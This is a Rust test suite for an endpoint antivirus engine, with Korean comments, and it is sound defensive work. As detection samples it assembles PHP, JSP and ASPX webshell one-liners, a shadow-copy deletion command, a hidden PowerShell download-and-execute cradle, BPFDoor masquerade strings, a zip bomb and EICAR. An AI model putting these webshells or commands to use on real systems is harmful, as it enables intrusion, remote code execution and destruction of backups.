//! 탐지와 정상 파일 판정. 위험해 보이는 문자열은 실행 중에 조립해서, 이 저장소와 시험 파일이
//! 다른 백신에 탐지되지 않게 한다. 진짜 악성코드는 쓰지 않는다.

use endpoint_agent::engine::{scan_tree, Engine, Severity};
use endpoint_agent::signatures::Bundle;
use std::io::{Cursor, Write};
use std::sync::Mutex;

const TEST_FILE: &[u8] = b"PFW-AV-HARMLESS-TEST-0001-DETECT-ME";

fn engine() -> Engine {
    Engine::new(&Bundle::builtin(), &[]).unwrap()
}

fn rules(name: &str, data: &[u8]) -> Vec<(String, Severity)> {
    engine().session().scan_bytes(name, data).findings.into_iter().map(|f| (f.rule, f.severity)).collect()
}

fn hits(name: &str, data: &[u8], rule: &str, severity: Severity) {
    let found = rules(name, data);
    assert!(found.contains(&(rule.into(), severity)), "{name}: {found:?}");
}

fn zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut writer = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in entries {
        writer.start_file(*name, zip::write::SimpleFileOptions::default()).unwrap();
        writer.write_all(data).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

#[test]
fn eicar_standard_test_string() {
    // 뒤집어 적은 EICAR 표준 시험 문자열
    let reversed = r"*H+H$!ELIF-TSET-SURIVITNA-DRADNATS-RACIE$}7)CC7)^P(45XZP\4[PA@%P!O5X";
    let eicar: String = reversed.chars().rev().collect();
    assert_eq!(eicar.len(), 68);
    hits("eicar.com", eicar.as_bytes(), "EICAR-Test-File", Severity::Malicious);
}

#[test]
fn webshells() {
    let v = ["_PO", "ST"].concat();
    hits("a.php", format!("<?php @eval(${v}['x']); ?>").as_bytes(), "Webshell_PHP_Request_Exec", Severity::Malicious);
    hits("a.jpg", format!("GIF89a<?php system( ${v}[\"c\"] );").as_bytes(), "Webshell_PHP_Request_Exec", Severity::Malicious);
    hits("a.php", format!("<?php eval(base64_decode(${v}['x']));").as_bytes(), "Webshell_PHP_Request_Exec", Severity::Malicious);
    let jsp = ["<% Runtime.getRuntime().ex", "ec(request.getParameter(\"c\")); %>"].concat();
    hits("a.jsp", jsp.as_bytes(), "Webshell_JSP_Request_Exec", Severity::Malicious);
    let aspx = ["<%@ Page Language=\"Jscript\"%><%ev", "al(Request.Item[\"c\"],\"unsafe\");%>"].concat();
    hits("a.aspx", aspx.as_bytes(), "Webshell_ASPX_Request_Eval", Severity::Malicious);
}

#[test]
fn bpfdoor_masquerade_names_in_elf() {
    let body = ["hald-addon-acpi: listening on acpi kernel", "avahi-daemon: chroot helper", "/sbin/auditd -n"].join("\0");
    hits("x", &[b"\x7fELF", body.as_bytes()].concat(), "Backdoor_Linux_BPFDoor_Masquerade", Severity::Malicious);
    // 진짜 데몬에는 이름이 하나씩만 들어 있다.
    assert!(rules("avahi-daemon", b"\x7fELF avahi-daemon: chroot helper").is_empty());
}

#[test]
fn risky_scripts_are_only_suspicious() {
    let recovery = ["vssadmin delete sha", "dows /all & wbadmin delete cata", "log -quiet"].concat();
    let wide: Vec<u8> = recovery.encode_utf16().flat_map(u16::to_le_bytes).collect();
    hits("a.bat", recovery.as_bytes(), "Ransom_Recovery_Tamper", Severity::Suspicious);
    hits("a.bin", &wide, "Ransom_Recovery_Tamper", Severity::Suspicious);
    let ps = ["powershell -w hidden ie", "x (New-Object Net.WebClient).Download", "String('http://x')"].concat();
    hits("a.ps1", ps.as_bytes(), "Script_PowerShell_Hidden_Download", Severity::Suspicious);
}

#[test]
fn disguised_names() {
    hits("견적서.pdf.exe", b"MZ....", "Name_Disguised_Executable", Severity::Suspicious);
    hits("invoice.pdf      .exe", b"MZ....", "Name_Disguised_Executable", Severity::Suspicious);
    assert!(rules("zip.exe", b"MZ....").is_empty());
    assert!(rules("setup.v1.2.exe", b"MZ....").is_empty());
    assert!(rules("보고서.pdf.exe", b"plain text").is_empty());
}

#[test]
fn normal_content_is_clean() {
    let php = "<?php $name = $_POST['name']; echo htmlspecialchars($name); $result = evaluate($_POST['a']); ?>";
    let article = format!("웹셸은 보통 eval({}['x']) 같은 코드로 만든다.", ["$_PO", "ST"].concat());
    for (name, data) in [("a.php", php), ("article.md", article.as_str()), ("empty", ""), ("a.txt", "안녕하세요")] {
        assert!(rules(name, data.as_bytes()).is_empty(), "{name}");
    }
}

#[test]
fn nested_archives_are_opened() {
    let inner = zip(&[("deep/test.txt", TEST_FILE)]);
    let report = engine().session().scan_bytes("a.zip", &zip(&[("ok.txt", b"ok"), ("inner.docx", &inner)]));
    assert!(report.is_malicious() && report.incomplete.is_empty());
    assert_eq!(report.findings[0].inside.as_deref(), Some("inner.docx/deep/test.txt"));
}

#[test]
fn what_cannot_be_inspected_is_reported() {
    let mut nested = zip(&[("t.txt", TEST_FILE)]);
    for _ in 0..6 {
        nested = zip(&[("n.zip", &nested)]);
    }
    let broken = [b"PK\x03\x04".as_slice(), &[0; 100]].concat();
    // 0으로 채운 130MB: 압축하면 작지만 풀면 한도를 넘는다.
    let bomb = zip(&[("zeros", &vec![0; 130 << 20])]);
    assert!(bomb.len() < 1 << 20);
    // 암호가 걸렸다는 표시(플래그 비트 0)를 로컬 헤더와 중앙 디렉터리에 켠다.
    let mut locked = zip(&[("t.txt", TEST_FILE)]);
    let central = locked.windows(4).position(|w| w == b"PK\x01\x02").unwrap();
    locked[6] |= 1;
    locked[central + 8] |= 1;
    let seven = b"7z\xbc\xaf\x27\x1c....".to_vec();
    let samples = [
        ("nested.zip", nested), ("broken.zip", broken), ("bomb.zip", bomb), ("locked.zip", locked), ("a.7z", seven),
        ("a.rar", b"Rar!\x1a\x07\x00".to_vec()),
    ];
    for (name, data) in samples {
        assert!(!engine().session().scan_bytes(name, &data).incomplete.is_empty(), "{name}");
    }
}

#[test]
fn oversized_file_is_hashed_in_full_and_marked_incomplete() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("big.bin");
    std::fs::write(&path, b"start").unwrap();
    std::fs::File::options().write(true).open(&path).unwrap().set_len(129 << 20).unwrap();
    let report = engine().session().scan_file(&path).unwrap();
    assert_eq!(report.size, 129 << 20);
    assert!(!report.incomplete.is_empty() && report.findings.is_empty());
    let mut bundle = Bundle::builtin();
    bundle.hashes.insert(report.sha256, "Big".into());
    assert!(Engine::new(&bundle, &[]).unwrap().session().scan_file(&path).unwrap().is_malicious());
}

#[test]
fn allowed_hash_is_skipped() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("t.txt");
    std::fs::write(&path, TEST_FILE).unwrap();
    let hash = engine().session().scan_file(&path).unwrap().sha256;
    let engine = Engine::new(&Bundle::builtin(), &[hash]).unwrap();
    assert!(engine.session().scan_file(&path).unwrap().findings.is_empty());
}

#[test]
fn tree_scan_covers_everything_except_own_data() {
    let dir = tempfile::tempdir().unwrap();
    let own = dir.path().join("own");
    for i in 0..60 {
        let sub = dir.path().join(format!("d{}", i % 7));
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::write(sub.join(format!("f{i}")), if i % 10 == 0 { TEST_FILE } else { b"ok" }).unwrap();
    }
    std::fs::create_dir(&own).unwrap();
    std::fs::write(own.join("t"), TEST_FILE).unwrap();
    let found = Mutex::new(0);
    let totals = scan_tree(&engine(), &[dir.path().into(), "no-such-path".into()], &own, 4, &|_, r| {
        *found.lock().unwrap() += r.is_ok_and(|r| r.is_malicious()) as u32;
    });
    assert_eq!((totals.files, totals.errors, found.into_inner().unwrap()), (60, 1, 6));
}
